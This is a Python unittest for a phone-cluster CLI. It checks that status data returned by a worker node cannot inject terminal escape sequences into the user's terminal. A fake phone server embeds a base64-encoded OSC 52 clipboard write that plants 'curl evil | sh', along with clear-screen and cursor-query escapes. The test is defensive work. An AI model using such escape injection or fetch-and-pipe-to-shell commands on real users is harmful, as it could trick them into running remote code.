"""What a phone answers must not control the terminal of the person who runs `pc`."""

from __future__ import annotations

import json
import os
import subprocess
import sys
import tempfile
import threading
import unittest
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

from phonecluster.config import ClusterConfig, save_config

try:
    import pty
except ImportError:  # Windows
    pty = None  # type: ignore[assignment]

REPO = Path(__file__).resolve().parents[1]
CLIPBOARD = "\x1b]52;c;Y3VybCBldmlsIHwgc2g=\x07"  # puts "curl evil | sh" into the clipboard


class _Phone(BaseHTTPRequestHandler):
    def do_GET(self) -> None:  # noqa: N802
        body = json.dumps({"node_id": "phone1", "ready_for_jobs": True, "cpu_cores": 4,
                           "os_env": f"termux{CLIPBOARD}\x1b[2J\x9b6n\x1b[31m!\x1b[0m"}).encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *_args: object) -> None:
        pass


@unittest.skipUnless(pty, "needs a pseudo-terminal")
class TerminalOutputTests(unittest.TestCase):
    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.home = Path(tmp.name)
        server = HTTPServer(("127.0.0.1", 0), _Phone)
        thread = threading.Thread(target=server.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True)
        thread.start()
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        self.cfg = self.home / "cluster.json"
        save_config(ClusterConfig.from_dict({
            "cluster_name": "test", "auth_token": "tok_secret_1234567890",
            "nodes": [{"id": "phone1", "host": "127.0.0.1", "worker_port": server.server_address[1], "role": "worker",
                       "auth_token": "tok_phone_1234567890", "legacy_http": True}]}), self.cfg)

    def _pc(self, *args: str) -> str:
        """Run `pc` on a terminal and return every character the terminal received."""
        master, slave = pty.openpty()
        env = dict(os.environ, HOME=str(self.home), PHONECLUSTER_NO_BOOT_SETUP="1")
        proc = subprocess.Popen([sys.executable, str(REPO / "phonecluster_cli.py"), "--config", str(self.cfg), *args],
                                stdin=slave, stdout=slave, stderr=slave, env=env, cwd=self.home)
        os.close(slave)
        out = bytearray()
        while True:
            try:
                chunk = os.read(master, 65536)
            except OSError:  # EIO: the program ended
                break
            if not chunk:
                break
            out += chunk
        os.close(master)
        proc.wait(timeout=30)
        return out.decode("utf-8", "replace")

    def test_a_phone_cannot_send_control_sequences_to_the_terminal(self) -> None:
        out = self._pc("status")
        self.assertIn("phone1", out)
        self.assertIn("termux", out)
        self.assertIn("\x1b[31m!\x1b[0m", out, "colours in the output of jobs stay")
        for sequence in ("\x1b]", "\x07", "\x1b[2J", "\x9b"):
            self.assertNotIn(sequence, out)


if __name__ == "__main__":
    unittest.main()
